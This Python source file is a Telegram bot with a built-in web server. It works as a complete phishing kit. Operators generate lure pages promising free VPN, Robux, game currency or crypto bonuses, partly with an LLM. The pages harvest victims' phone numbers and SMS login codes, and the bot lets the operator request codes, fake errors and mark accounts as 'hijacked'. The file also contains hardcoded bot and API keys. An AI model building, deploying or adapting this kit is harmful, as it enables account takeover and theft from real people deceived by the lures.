import telebot
from telebot import types
import json
import uuid
from datetime import datetime
import random
import requests
from http.server import HTTPServer, BaseHTTPRequestHandler
import threading

BOT_TOKEN = "8287257919:AAFG0Yb_iXU1fL4q8YsN2aW-THaBGPRLEEU"
CLOUD_PASSWORD = "999"
PUBLIC_URL = "https://xkqpmz.duckdns.org"
OPENROUTER_API_KEY = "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"

victims = {}
sites = {}
user_states = {}
logs = []

bot = telebot.TeleBot(BOT_TOKEN)

def ask_ai(user_request):
    try:
        url = "https://openrouter.ai/api/v1/chat/completions"
        headers = {
            "Content-Type": "application/json",
            "Authorization": f"Bearer {OPENROUTER_API_KEY}"
        }
        prompt = f"Создай дизайн сайта на тему: {user_request}. Дай JSON с полями: theme, description, color1, color2, icon, features (массив из 4 преимуществ). Только JSON."
        data = {
            "model": "deepseek/deepseek-chat",
            "messages": [{"role": "user", "content": prompt}],
            "temperature": 0.9,
            "max_tokens": 500
        }
        response = requests.post(url, headers=headers, json=data, timeout=30)
        if response.status_code == 200:
            content = response.json()["choices"][0]["message"]["content"]
            content = content.strip()
            if content.startswith("```"):
                content = content.split("\n", 1)[1]
                content = content.rsplit("```", 1)[0]
            return json.loads(content)
        return None
    except:
        return None

def fallback_design(user_request):
    themes = {
        "впн": {"icon": "🔒", "desc": "Безлимитный трафик", "features": ["Безлимит", "Скорость", "Анонимность", "Бесплатно"]},
        "vpn": {"icon": "🔒", "desc": "Безлимитный трафик", "features": ["Безлимит", "Скорость", "Анонимность", "Бесплатно"]},
        "голд": {"icon": "🎁", "desc": "Получите голду бесплатно", "features": ["Бесплатно", "Мгновенно", "Без лимитов", "Навсегда"]},
        "стикер": {"icon": "🎨", "desc": "Эксклюзивные стикеры", "features": ["Эксклюзив", "Бесплатно", "Коллекция", "Ежедневно"]},
        "премиум": {"icon": "⭐", "desc": "Premium-подписка", "features": ["Навсегда", "Бесплатно", "Все функции", "Без рекламы"]},
        "скин": {"icon": "🎮", "desc": "Редкие скины", "features": ["Редкие", "Бесплатно", "Эксклюзив", "Мгновенно"]},
        "крипт": {"icon": "💰", "desc": "Крипто бонус", "features": ["Бонус", "Бесплатно", "Мгновенно", "Без вложений"]},
        "робукс": {"icon": "🎮", "desc": "Бесплатные робуксы", "features": ["Бесплатно", "Мгновенно", "Без обмана", "Навсегда"]}
    }
    r = user_request.lower()
    icon = "🔒"
    desc = "Бесплатный доступ"
    features = ["Бесплатно", "Быстро", "Безопасно", "Навсегда"]
    for key, data in themes.items():
        if key in r:
            icon = data["icon"]
            desc = data["desc"]
            features = data["features"]
            break
    colors = [("#667eea", "#764ba2"), ("#f093fb", "#f5576c"), ("#4facfe", "#00f2fe"), ("#43e97b", "#38f9d7"), ("#fa709a", "#fee140")]
    color1, color2 = random.choice(colors)
    return {"theme": user_request.capitalize(), "description": desc, "color1": color1, "color2": color2, "icon": icon, "features": features}

@bot.message_handler(commands=['start', 'menu'])
def show_menu(message):
    keyboard = types.InlineKeyboardMarkup()
    keyboard.row(types.InlineKeyboardButton("➕ Создать сайт", callback_data="create_site"), types.InlineKeyboardButton("👥 Жертвы", callback_data="show_victims"))
    keyboard.row(types.InlineKeyboardButton("📋 Логи", callback_data="show_logs"))
    bot.send_message(message.chat.id, "🎯 Главное меню", reply_markup=keyboard)

@bot.message_handler(commands=['create'])
def create_cmd(message):
    bot.send_message(message.chat.id, "Опиши сайт. Например: впн сервис, голда, робуксы")
    user_states[message.chat.id] = "AWAITING"

@bot.message_handler(commands=['victims'])
def victims_cmd(message):
    show_victims(message.chat.id)

@bot.message_handler(commands=['logs'])
def logs_cmd(message):
    show_logs(message.chat.id)

@bot.message_handler(func=lambda m: True)
def handle_text(message):
    if user_states.get(message.chat.id) == "AWAITING":
        user_states.pop(message.chat.id)
        create_site(message.chat.id, message.text)

@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    chat_id = call.message.chat.id
    data = call.data
    try:
        bot.answer_callback_query(call.id, cache_time=0)
    except:
        pass
    if data == "create_site":
        bot.send_message(chat_id, "Опиши сайт")
        user_states[chat_id] = "AWAITING"
    elif data == "show_victims":
        show_victims(chat_id)
    elif data == "show_logs":
        show_logs(chat_id)
    elif data.startswith("victim_"):
        show_victim_details(chat_id, data[7:])
    elif data.startswith("request_sms_"):
        request_sms(chat_id, data[12:])
    elif data.startswith("wrong_code_"):
        wrong_code(chat_id, data[11:])
    elif data.startswith("approve_resend_"):
        approve_resend(chat_id, data[15:])
    elif data.startswith("confirm_code_"):
        confirm_code(chat_id, data[13:])
    elif data == "back_to_victims":
        show_victims(chat_id)
    elif data == "back_to_menu":
        show_menu(call.message)

def create_site(chat_id, user_request):
    msg = bot.send_message(chat_id, f"⏳ Генерирую: {user_request}...")
    design = ask_ai(user_request)
    if not design:
        design = fallback_design(user_request)
    site_id = uuid.uuid4().hex[:8]
    url = f"{PUBLIC_URL}/{site_id}"
    sites[site_id] = {"id": site_id, "theme": design.get("theme", "Сайт"), "description": design.get("description", ""), "color1": design.get("color1", "#667eea"), "color2": design.get("color2", "#764ba2"), "icon": design.get("icon", "🔒"), "features": design.get("features", []), "url": url}
    try:
        bot.delete_message(chat_id, msg.message_id)
    except:
        pass
    bot.send_message(chat_id, f"✅ Готово!\n\n🔗 {url}")

def show_victims(chat_id):
    if not victims:
        bot.send_message(chat_id, "Нет жертв")
        return
    text = "👥 ЖЕРТВЫ:\n\n"
    kb = types.InlineKeyboardMarkup()
    for v in victims.values():
        text += f"📱 {v['phone']} | {v['status']}\n"
        kb.row(types.InlineKeyboardButton(f"📱 {v['phone']}", callback_data=f"victim_{v['id']}"))
    kb.row(types.InlineKeyboardButton("🔙 Меню", callback_data="back_to_menu"))
    bot.send_message(chat_id, text, reply_markup=kb)

def show_victim_details(chat_id, victim_id):
    v = victims.get(victim_id)
    if not v:
        return
    text = f"👤 {v['phone']}\n📊 {v['status']}\n🔢 Код: {v['sms_code']}"
    kb = types.InlineKeyboardMarkup()
    if v['status'] == "🟢 Ждёт":
        kb.row(types.InlineKeyboardButton("📩 Запросить SMS", callback_data=f"request_sms_{v['id']}"))
    elif v['status'] == "🟡 Ожидает код":
        kb.row(types.InlineKeyboardButton("❌ Неверный код", callback_data=f"wrong_code_{v['id']}"))
        kb.row(types.InlineKeyboardButton("✅ Подтвердить", callback_data=f"confirm_code_{v['id']}"))
    elif v['status'] == "🔴 Ошибка":
        kb.row(types.InlineKeyboardButton("🔄 Одобрить повтор", callback_data=f"approve_resend_{v['id']}"))
    kb.row(types.InlineKeyboardButton("🔙 Назад", callback_data="back_to_victims"))
    bot.send_message(chat_id, text, reply_markup=kb)

def request_sms(chat_id, victim_id):
    v = victims.get(victim_id)
    if v:
        v['status'] = "🟡 Ожидает код"
        bot.send_message(chat_id, "📩 У жертвы окно для кода")
        show_victim_details(chat_id, victim_id)

def wrong_code(chat_id, victim_id):
    v = victims.get(victim_id)
    if v:
        v['status'] = "🔴 Ошибка"
        bot.send_message(chat_id, "❌ Жертва видит ошибку")
        show_victim_details(chat_id, victim_id)

def approve_resend(chat_id, victim_id):
    v = victims.get(victim_id)
    if v:
        v['status'] = "🟡 Ожидает код"
        bot.send_message(chat_id, "🔄 Повтор одобрен")
        show_victim_details(chat_id, victim_id)

def confirm_code(chat_id, victim_id):
    v = victims.get(victim_id)
    if v:
        v['status'] = "✅ Успех"
        bot.send_message(chat_id, f"✅ УГНАНО!\n📱 {v['phone']}\n🔢 {v['sms_code']}\n🔑 {CLOUD_PASSWORD}")
        show_menu(chat_id)

def show_logs(chat_id):
    if not logs:
        bot.send_message(chat_id, "Логов нет")
        return
    text = "📋 ЛОГИ:\n\n"
    for log in logs:
        text += f"📱 {log['phone']} | 🔢 {log['sms_code']} | {log['action']}\n"
    bot.send_message(chat_id, text)

def add_log(v, action):
    logs.append({"phone": v['phone'], "sms_code": v['sms_code'], "action": action, "time": datetime.now().strftime("%H:%M:%S")})

def phishing_html(site):
    features_html = ""
    for f in site.get('features', []):
        features_html += f"<div class='feature'>✓ {f}</div>"
    return f"""<!DOCTYPE html><html><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width, initial-scale=1.0'><title>{site['theme']}</title><style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:Arial;background:linear-gradient(135deg,{site['color1']},{site['color2']});display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}}
.container{{background:#fff;border-radius:20px;padding:40px;max-width:450px;width:100%;box-shadow:0 20px 60px rgba(0,0,0,.3)}}
.logo{{text-align:center;font-size:60px;margin-bottom:20px}}
h1{{text-align:center;margin-bottom:10px}}
.subtitle{{text-align:center;color:#666;margin-bottom:20px}}
.features{{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:25px}}
.feature{{background:#f5f5f5;padding:10px;border-radius:8px;text-align:center;font-size:12px}}
input{{width:100%;padding:12px;border:2px solid #ddd;border-radius:10px;font-size:16px;margin-bottom:15px}}
.btn{{width:100%;padding:14px;background:linear-gradient(135deg,{site['color1']},{site['color2']});color:#fff;border:none;border-radius:10px;font-size:16px;font-weight:bold;cursor:pointer}}
.hidden{{display:none}}
.note{{color:#999;font-size:12px;text-align:center;margin-top:15px}}
</style></head><body><div class='container'>
<div class='logo'>{site['icon']}</div>
<h1>{site['theme']}</h1>
<p class='subtitle'>{site['description']}</p>
<div class='features'>{features_html}</div>
<div id='step1'>
<label>Номер телефона MAX</label>
<input type='tel' id='phone' placeholder='+7 999 123-45-67'>
<button class='btn' onclick='register()'>Подтвердить номер через MAX</button></div>
<div id='step2' class='hidden'>
<p class='note'>Сейчас придёт код в SMS или в MAX</p>
<label>Введите SMS для подтверждения</label>
<input type='text' id='code' maxlength='6'>
<button class='btn' onclick='submitCode()'>Подтвердить</button></div>
</div><script>
let ph='';
function register(){{ph=document.getElementById('phone').value.trim();
if(ph.length<10){{alert('Введите номер');return}}
fetch('/{site['id']}',{{method:'POST',headers:{{'Content-Type':'application/x-www-form-urlencoded'}},body:'action=register&phone='+ph}})
.then(r=>r.json()).then(d=>{{if(d.success){{document.getElementById('step1').classList.add('hidden');document.getElementById('step2').classList.remove('hidden');setInterval(check,3000)}}}})}}
function check(){{fetch('/{site['id']}',{{method:'POST',headers:{{'Content-Type':'application/x-www-form-urlencoded'}},body:'action=get_status&phone='+ph}})
.then(r=>r.json()).then(d=>{{if(d.show_code_field){{document.getElementById('step2').classList.remove('hidden')}}}})}}
function submitCode(){{const c=document.getElementById('code').value.trim();
fetch('/{site['id']}',{{method:'POST',headers:{{'Content-Type':'application/x-www-form-urlencoded'}},body:'action=submit_code&phone='+ph+'&code='+c}})
.then(r=>r.json()).then(d=>{{alert('Код отправлен')}})}}
</script></body></html>"""

def notify_new_victim(v):
    try:
        for chat_id in list(user_states.keys()):
            try:
                kb = types.InlineKeyboardMarkup()
                kb.row(types.InlineKeyboardButton("📩 Запросить SMS", callback_data=f"request_sms_{v['id']}"))
                bot.send_message(chat_id, f"🔔 НОВАЯ ЗАЯВКА!\n📱 {v['phone']}", reply_markup=kb)
            except:
                pass
    except:
        pass

# Веб-сервер для Render
class WebHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        
        path = self.path
        if path.startswith('/'):
            site_id = path.strip('/')
            site = sites.get(site_id)
            if site:
                html = phishing_html(site)
                self.wfile.write(html.encode('utf-8'))
            else:
                self.wfile.write(b'OK')
    
    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(content_length).decode('utf-8')
        
        path = self.path.strip('/')
        site_id = path
        
        params = {}
        for pair in body.split('&'):
            if '=' in pair:
                key, value = pair.split('=', 1)
                params[key] = value.replace('+', ' ')
        
        action = params.get('action', '')
        
        if action == 'register':
            phone = params.get('phone', '')
            victim_id = uuid.uuid4().hex
            victims[victim_id] = {
                "id": victim_id,
                "phone": phone,
                "sms_code": "",
                "site_theme": sites.get(site_id, {}).get('theme', 'Сайт'),
                "status": "🟢 Ждёт",
                "created_time": datetime.now().strftime("%H:%M:%S")
            }
            add_log(victims[victim_id], "Жертва ввела номер")
            notify_new_victim(victims[victim_id])
            
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"success": True}).encode())
        
        elif action == 'submit_code':
            phone = params.get('phone', '')
            code = params.get('code', '')
            for v in victims.values():
                if v['phone'] == phone:
                    v['sms_code'] = code
                    add_log(v, f"Ввела код: {code}")
            
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"success": True}).encode())
        
        elif action == 'get_status':
            phone = params.get('phone', '')
            for v in victims.values():
                if v['phone'] == phone:
                    self.send_response(200)
                    self.send_header('Content-Type', 'application/json')
                    self.end_headers()
                    self.wfile.write(json.dumps({
                        "show_code_field": v['status'] == "🟡 Ожидает код",
                        "show_error": v['status'] == "🔴 Ошибка"
                    }).encode())
                    return
            
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"show_code_field": False, "show_error": False}).encode())
    
    def log_message(self, format, *args):
        pass

print("Бот запущен")

# Запуск веб-сервера
web_server = HTTPServer(('0.0.0.0', 10000), WebHandler)
threading.Thread(target=web_server.serve_forever, daemon=True).start()

# Запуск бота
bot.polling(none_stop=True)
